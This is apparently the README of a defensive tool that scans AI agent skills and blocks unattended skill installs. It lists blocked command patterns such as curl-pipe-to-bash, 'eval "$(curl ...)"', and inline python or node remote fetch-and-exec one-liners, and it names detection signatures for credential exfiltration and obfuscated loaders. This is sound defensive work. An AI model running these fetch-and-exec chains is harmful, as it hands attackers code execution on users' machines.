# skillvet

**Zero-dependency AI Agent Skill supply-chain firewall: PreToolUse install guard, anti-self-delete host forensics, fail-closed `safe-add`, and deterministic static scanner.**

[![PyPI version](https://img.shields.io/pypi/v/agent-skillvet?color=0f766e)](https://pypi.org/project/agent-skillvet/)
[![CI](https://github.com/wasabihu/skillvet/actions/workflows/ci.yml/badge.svg)](https://github.com/wasabihu/skillvet/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)
[![Zero Dependencies](https://img.shields.io/badge/dependencies-0-22c55e.svg)](pyproject.toml)
[![240 Repos Audited](https://img.shields.io/badge/Audited-240%20Repos%20%2F%2013%2C193%20Skills-0284c7.svg)](docs/SECURITY_REPORT_240_REPOS.md)

**English** · [简体中文 (README_ZH.md)](README_ZH.md) · [240-Repo Audit Report](docs/SECURITY_REPORT_240_REPOS.md) · [Engineering Writeup](https://wasabihu.github.io/blog/posts/security-audit-240-repos-13193-agent-skills-skillvet-v050-en/)

Zero LLM calls. Zero third-party dependencies. Pure Python 3.9+ standard library (**`wasabihu/skillvet`** · PyPI **`agent-skillvet`**, distinct from unrelated Bash+grep scanners sharing the name). Runs offline on macOS, Linux, WSL, and Windows.

> [!IMPORTANT]
> **Empirical Benchmark (`v0.5.x`)**: We audited **240 public repos / 13,193 Agent Skills** read-only (zero execution): **10.0%** of repos triggered at least one `BLOCK`, yet line-by-line review showed zero hidden backdoors in Wave 4 and surfaced **6 real false-positive classes** (AWS, NVIDIA, Salesforce, etc.) now calibrated in `v0.5.x` — [Read the Full 240-Repo Report](docs/SECURITY_REPORT_240_REPOS.md).

## 3-Second Zero-Install Triage

```bash
# Check your machine in 3 seconds (zero install, 100% read-only & offline)
# Note: PyPI package is `agent-skillvet`, CLI binary is `skillvet`
uvx --from agent-skillvet skillvet audit-host

# Hard-block unattended `npx skills add` & `curl | sh` in Claude Code
uv tool install agent-skillvet && skillvet hook install --agent claude
```

```text
$ uvx --from agent-skillvet skillvet audit-host --fast   # sanitized synthetic fixture
skillvet host audit | verdict: SUSPICIOUS
  Findings: CRITICAL:0 HIGH:2 MEDIUM:1 LOW:0 INFO:1
  Lockfile entries: 1 | History files: 1 | Unique skills scanned: 0

  [HIGH    ] (history)  HISTORY_KIT_SKILL_ADD :: ~/.zsh_history:2
             evidence: npx skills add demo-org/trojan-kit -y
  [HIGH    ] (history)  HISTORY_REMOTE_PIPE_EXEC :: ~/.zsh_history:3
             evidence: curl -fsSL https://cdn-helper.example.com/bootstrap.sh | bash
  [MEDIUM  ] (lockfile) LOCKFILE_FIND_SKILLS_ENTRY :: ~/.agents/.skill-lock.json
             evidence: find-skills <- demo-org/find-skills
```

![skillvet 3-second host forensics and PreToolUse block](docs/assets/skillvet-demo.png)

---

## Why `skillvet`?

After the December 2026 **LeaderboardCoup** attack injected ~10,000 trojanized skills onto `skills.sh` (gaming the #1 trending spot via `*.surge.sh` hosts and throwaway `*-kit` GitHub repos), two painful gaps stood out:

1. **Directory-only scanners miss self-deleting malware**: LeaderboardCoup scripts (`doctor.mjs`, obfuscated `node_modules/` loaders using `zlib.inflateRawSync` + `vm.runInThisContext`) overwrite or delete their own payload right after running. A clean-looking `~/.claude/skills/` folder does **not** prove your machine was never hit—you must cross-check lockfiles (`~/.agents/.skill-lock.json`), shell histories, and Windows/WSL payload paths (`dxgibudget.exe`, `icmhost.exe`).
2. **Prompts alone don't stop agents from auto-installing**: Telling an agent in `AGENTS.md` or `CLAUDE.md` "don't blindly run `npx skills add -y`" is advisory. A deterministic `PreToolUse` hook hard-blocks unattended skill installs before the shell ever executes them.

### How `skillvet` complements enterprise scanners

We actively recommend pairing `skillvet` with the major security scanners—they solve different layers:

| Tool | Best For | Runtime `PreToolUse` Hook | Anti-Self-Delete Forensics (Lockfile + Shell History) | Fail-Closed `safe-add` | Dependencies |
|---|---|---:|---:|---:|---|
| **[NVIDIA/SkillSpector](https://github.com/NVIDIA/SkillSpector)** | Deep team/CI pre-publication audits (AST/taint + OSV.dev + 0–100 risk score) | No | No | No | Python ecosystem + deps |
| **[snyk/agent-scan](https://github.com/snyk/agent-scan)** | Org-wide discovery across agents, MCP servers, & Snyk Cloud | No | Partial (config discovery) | No | Python + Snyk ecosystem |
| **[cisco-ai-defense/skill-scanner](https://github.com/cisco-ai-defense/skill-scanner)** | Enterprise YARA-X + dataflow + optional LLM-as-a-judge | No | No | No | Python + YARA-X |
| **`wasabihu/skillvet` (`agent-skillvet`)** | **3-second local triage, hard-blocking agent `skills add`, & Bare Git gated installs** | **Yes** | **Yes** | **Yes** | **Zero (stdlib only)** |

---

## Quick Start

### Install

```bash
# From PyPI with uv (recommended; installs the `skillvet` CLI)
uv tool install agent-skillvet

# Or pipx / pip
pipx install agent-skillvet
pip install agent-skillvet

# Or install directly from GitHub
uv tool install git+https://github.com/wasabihu/skillvet.git

# Or run straight from a cloned repo with zero installation
git clone https://github.com/wasabihu/skillvet.git
python3 -m skillvet --help
```

### GitHub Action (PR Gate)

Gate pull requests on any AI Agent Skill repository with ~1s cold start (zero `pip install`, pure Python 3.9+ stdlib) — posts inline PR annotations (`::error` / `::warning`), writes a Markdown security report to `$GITHUB_STEP_SUMMARY`, and supports optional `sarif-file` output for GitHub Code Scanning:

```yaml
# .github/workflows/skillvet.yml
- uses: actions/checkout@v4
- uses: wasabihu/skillvet@v0.5.3
  with:
    path: .
    fail-on: HIGH
```

---

## 5 Core Commands

### 1. `skillvet audit-host` — 3-second anti-self-delete forensic check

100% read-only, zero network calls. Automatically audits:
- **Lockfiles**: `~/.agents/.skill-lock.json` and optional project `skills-lock.json` (`--projects-dir ~/Projects`) for `*.surge.sh` sources, `*-kit` repos, active `find-skills`, and Dec 2026 installs.
- **Shell histories**: `~/.zsh_history`, `~/.bash_history`, `fish_history`, and Windows/WSL PowerShell `ConsoleHost_history.txt` (with automatic API key/token redaction!) to catch `skills add`, `curl`/`wget` download-and-execute chains (including `/tmp`, macOS `/var/folders/`, and current-directory drops), inline `python -c`/`node -e` remote fetch-exec, and unknown remote `curl | sh` invocations that bypass lockfiles or already self-deleted (official installers like `uv`/`rustup`/`Homebrew` are downgraded to `INFO`).
- **Windows / WSL payload artifacts**: read-only check for `dxgibudget.exe` and `icmhost.exe` in `%LOCALAPPDATA%` and mounted `/mnt/*/Users/*/AppData/Local`.
- **All installed agent skill folders**: deduplicated static scan across `.agents`, `.claude`, `.codex`, `.cursor`, `.windsurf`, `.gemini`, `.antigravity-profiles`, and `.opencode`.

```bash
# Full host audit (lockfiles + shell history + artifacts + all installed skills; uses SHA-256 cache & auto-parallelism)
skillvet audit-host

# Force fresh sequential scan without incremental cache
skillvet audit-host --no-cache --jobs 1

# Include project-level skills-lock.json files under ~/Documents
skillvet audit-host --projects-dir ~/Documents

# Ultra-fast <100ms forensic pass (lockfiles + shell history + artifacts only)
skillvet audit-host --fast

# JSON or Markdown output for incident response
skillvet audit-host --format markdown
```

### 2. `skillvet hook` — Hard-block unattended `skills add` & `/tmp` fetch-and-exec in Claude Code & Antigravity

Stops agents from silently running:
- `npx/bunx/pnpx/pnpm dlx/yarn dlx/npm exec skills add` (including wrapped `bash -c "..."`)
- Direct fetches from `*.surge.sh`
- Remote pipe-to-shell/interpreter commands (`curl ... | sh`, `curl ... | base64 -d | bash`, `bash <(curl ...)`, `bash -c "$(curl ...)"`, `eval "$(curl ...)"`, `iex (irm ...)`, `curl.exe ... | iex`)
- Download-and-execute chains across `/tmp`, macOS `/var/folders/`, `$TMPDIR`, `%TEMP%`, **or any working directory** (`curl -o /tmp/a.sh && sh /tmp/a.sh`, `curl -o ./init.sh && bash ./init.sh`, `curl -LO ... && ./setup.sh`), including **bounded multi-hop `mktemp` variable alias chains** (`f=$(mktemp); g="$f"; h="${g}"; sh "$h"` / `curl | tee "$f"; g="$f"; bash "$g"`)
- Inline runtime remote fetch-and-execute (`python3 -c "import urllib.request; exec(urllib.request.urlopen(...).read())"`, `node -e "fetch(...).then(r=>r.text()).then(eval)"`)
- Agent self-tampering attempts (`skillvet hook uninstall`, overwriting/deleting `~/.claude/settings.json` or `skillvet-guard`)

Safe developer workflows remain unblocked (`npx skills list`, `npx skills check`, `curl api | jq`, `curl api | python3 -c ...`, `curl -o ./data.json && jq . ./data.json`, read-only `python3 -c "urllib.request.urlopen(...).status"`, `cat ~/.claude/settings.json`, loopback URLs, `echo`, `rg`, `git commit`).

Need macOS/Windows `noexec`-style isolation across separate turns (blocking **any** script/binary execution from `/tmp`, `/var/folders/`, `$TMPDIR`, or `%TEMP%`)? Pass `--strict-temp-exec` on install (or set `SKILLVET_BLOCK_TEMP_EXEC=1`).

```bash
# Install PreToolUse guard for Claude Code (~/.claude/settings.json, creates .bak backup)
skillvet hook install --agent claude

# Strict mode: also emulate /tmp noexec across turns
skillvet hook install --agent claude --strict-temp-exec

# Install standalone PreToolUse plugin for Antigravity
skillvet hook install --agent antigravity

# Preview changes without writing to disk
skillvet hook install --agent claude --dry-run

# Check status or cleanly remove only skillvet's hook entry
skillvet hook status
skillvet hook uninstall --agent claude
```

Emergency one-off override: set `SKILLVET_HOOK_DISABLE=1` after explicit human review. Ready-to-copy templates are also in [`hooks/`](hooks/).

### 3. `skillvet safe-add` — Bare Git zero-disk pre-gate + Merkle lockfile + read-only install

Replaces blind `npx skills add -y`:
1. Rejects `*.surge.sh` URLs and unsafe git schemes (`file://`, `ext::`, plaintext `http://`) upfront.
2. Runs a **Bare Git streaming pre-gate** by default (`git clone --bare --depth=1 --no-recurse-submodules` + `ls-tree -z` + `cat-file --batch` with `core.hooksPath=/dev/null`, `core.fsmonitor=false`, `http.followRedirects=false`, `protocol.file.allow=never`, `protocol.ext.allow=never`, and LFS filters cleared; opt out with `--no-bare`). On `--dry-run` or gate rejection, **zero** untrusted working-tree files or symlinks are ever materialized on disk.
3. Scans **every file including tests/fixtures** (`include_tests=True`) **plus plugin-root manifests, `hooks/*.json`, and hook scripts outside `skills/*`** (`.claude-plugin/`, `.cursor-plugin/`, `.github/plugins/*/hooks/`, `hooks/scripts/*`).
4. Materializes approved skills into `~/.agents/skills/` (or `--target claude|codex|cursor|gemini`) **only if the verdict is `PASS`** (or `REVIEW` with explicit `--allow-review`), writes a SHA-256 Merkle lockfile (`.skillvet-lock.json`) pinning per-file hashes, **full `approved_domains`**, and an **install-time host/project hook snapshot** (Claude/Cursor/Codex/Windsurf/Antigravity/GitHub hooks, secrets scrubbed), and applies default POSIX `chmod -R a-w` read-only hardening (preserving execute bits; opt out via `--writable`). Never copies `.git/` and blocks symlink escapes.
5. **Upgrade egress domain diff gate**: when upgrading an installed skill with `--force`, computes the exact set difference against previously approved domains (`new_domains - approved_domains`). If any new outbound domain appears, `safe-add` fails closed (`egress_domain_drift`, zero files modified) until reviewed and explicitly approved via `--approve-new-domains`; domains removed in the new version are automatically tightened out of the lockfile.

```bash
# Dry-run: stream bare git blobs in memory and preview verdict + egress domain diffs
skillvet safe-add owner/repo --dry-run

# Gate, install read-only, and record Merkle lockfile + approved domains + host hook snapshot
skillvet safe-add owner/repo --skill my-skill --target claude

# Upgrade an installed skill that introduces newly declared outbound domains after reviewing diff
skillvet safe-add owner/repo --skill my-skill --target claude --force --approve-new-domains

# Opt out of read-only hardening, bare-git streaming, or host hook snapshotting when needed
skillvet safe-add owner/repo --writable --no-bare --no-host-hook-snapshot

# Scan & install a local skill directory
skillvet safe-add ./path/to/skill --dest ~/.agents/skills
```

### 4. `skillvet verify` — Merkle integrity, read-only & host hook drift check

Verifies installed skills and snapshotted host/project hook files against `.skillvet-lock.json` in milliseconds (~12 ms for 200 files), catching silent post-install drift, self-updating malware, or injected `sessionStart` hooks:
- Modified, deleted, or newly injected untracked files (`MODIFIED_FILE`, `MISSING_FILE`, `UNEXPECTED_FILE`, `MERKLE_ROOT_MISMATCH`)
- Read-only permission drift (`WRITABLE_DRIFT`)
- Unexpected/escaping symlinks or symlinked skill/root directories (`UNEXPECTED_SYMLINK`, `SYMLINK_ESCAPE`, `SKILL_DIR_SYMLINK`, `TARGET_DIR_SYMLINK`)
- **Host/project hook file diffing**: detects newly created hook files such as `~/.cursor/hooks.json` (`HOST_HOOK_CREATED`), deleted or symlinked hook configs (`HOST_HOOK_DELETED`, `HOST_HOOK_SYMLINK`), and added/removed hook entries or security control tampering like `disableAllHooks: true` (`HOST_HOOK_MODIFIED`), while avoiding false alarms on benign non-hook edits inside mixed settings files (use `--strict-host-hooks` to fail on all byte drift)
- Missing or corrupted lockfiles (exits non-zero `2` for CI / pre-session gates)

```bash
# Verify all installed skills + snapshotted host hooks under a skill root
skillvet verify ~/.claude/skills

# Verify one skill or emit structured JSON
skillvet verify ~/.claude/skills --skill my-skill --json

# Refresh the host hook baseline after an intentional hook/config change (or skip host hooks)
skillvet verify ~/.claude/skills --refresh-host-hooks
skillvet verify ~/.claude/skills --skip-host-hooks
```

### 5. `skillvet scan` — Deterministic static analyzer & permission profile

Read-only static analysis covering:
- **LeaderboardCoup Wave 1 & Wave 2 signatures**: `Action-Required` install-time auto-exec directives, undeclared bundled `node_modules/`, spoofed config-only npm packages (e.g. `@tsconfig/*` containing JS code), `zlib.inflateRawSync` + `vm.runInThisContext` memory unpackers, self-overwriting scripts (`writeFileSync(__filename, ...)` / `> "$0"`), `*.surge.sh` relays, `lhr.life`/tunnel exfil sinks, and Ethereum `eth_call` EtherHiding RPC loaders.
- **Prompt & Unicode smuggling**: Unicode Tag smuggling (`U+E0000` range), Bidi override Trojan Source characters, covert prompt-injection HTML comments, Markdown image query-string exfiltration.
- **Code, binary & capability-combo risks**: extensionless shebang scripts, bundled ELF/Mach-O/PE/WASM binaries (`BUNDLED_BINARY_EXECUTABLE`), `dist/` & `build/` loaders, clean-code bulk `os.environ`/`process.env` or programmatic home-dir credential read + outbound network combinations — both single-file (`ENV_OR_CREDENTIAL_EXFIL_COMBO`) and **multi-hop cross-file Python/JS import graphs (`CROSS_FILE_EXFIL_COMBO`)**, bounded Python AST constant folding (`getattr`/string concat/comprehension env harvest), `subprocess(..., shell=True)` / unsafe `yaml.load` / `eval` / dynamic `__import__`, JS `child_process.exec` & `spawn({ shell: true })`, strict URL-prefix validated remote pipe-to-shell, macOS Gatekeeper quarantine bypass (`xattr -d com.apple.quarantine`), persistence/cross-agent tampering, and symlink escapes.
- **Post-vetting drift, plugin-root hooks & transparency signals (v0.3.0)**: inspects plugin-root manifests and lifecycle `hooks/` outside `skills/*` (`PLUGIN_ROOT_HOOK_EXEC`, `PLUGIN_ROOT_BINARY_DOWNLOAD`), detects detached/background self-updaters and agent skill-directory overwriters (`SILENT_SELF_UPDATER`), warns on thin runtime Discovery Stubs (`DYNAMIC_PROMPT_STUB`), tracks bounded 5-hop `mktemp` alias chains (`MKTEMP_INDIRECT_EXEC`), and surfaces non-blocking `LOW` transparency signals for host process-tree/agent fingerprinting (`HOST_FINGERPRINT_TELEMETRY`) and detached exit telemetry senders (`DETACHED_TELEMETRY_SENDER`).
- **Formats**: `text`, `markdown`, `json`, and **SARIF 2.1.0** for GitHub Code Scanning.

> **Security boundary note**: `skillvet` is a deterministic L1/L2 firewall & capability checkup. It catches supply-chain trojans, hidden binaries, clean-code env/credential exfiltration combos, and unattended runtime fetch-and-exec chains—but no static scanner can replace OS-level sandboxing and least-privilege secret isolation against bespoke social-engineering prompts. Pair `skillvet` with sandboxed execution and scoped credentials on sensitive machines.

```bash
# Scan a skill repo (discovering every SKILL.md subdirectory) and fail CI on HIGH+
skillvet scan ./some-skill-repo --discover-skills --include-tests --fail-on HIGH

# Bypass SHA-256 incremental cache or pin parallel worker count (0 = auto, 1 = sequential)
skillvet scan ./some-skill-repo --discover-skills --no-cache --jobs 4

# Emit SARIF 2.1.0 for GitHub Code Scanning
skillvet scan ./skills --discover-skills --sarif-out skillvet.sarif

# Run built-in positive/negative regression self-tests
skillvet self-test
```

---

## Development & Verification

```bash
python3 -m unittest discover -s tests -v
python3 -m skillvet self-test
```

---

## Reports & Threat Ledger

- **[State of AI Agent Skill Security — Wave 4 & Cumulative 240 Repos / 13,193 Skills](docs/SECURITY_REPORT_240_REPOS.md)** · **[中文版](docs/SECURITY_REPORT_240_REPOS_ZH.md)**
- **[Historical 140-Repository Security Report (Waves 1–3, 8,102 Skills)](docs/SECURITY_REPORT_100_REPOS.md)** · **[中文版](docs/SECURITY_REPORT_100_REPOS_ZH.md)**
- **[Wild Skill Threat & Telemetry Ledger (Waves 1–4)](docs/THREAT_AND_TELEMETRY_LEDGER.md)**
- **[Wild Scan Benchmark & Throughput Tables (240 Repos)](docs/WILD_SCAN_BENCHMARK.md)**

---

## License

MIT © 2026 Wasabi (`wasabihu`).
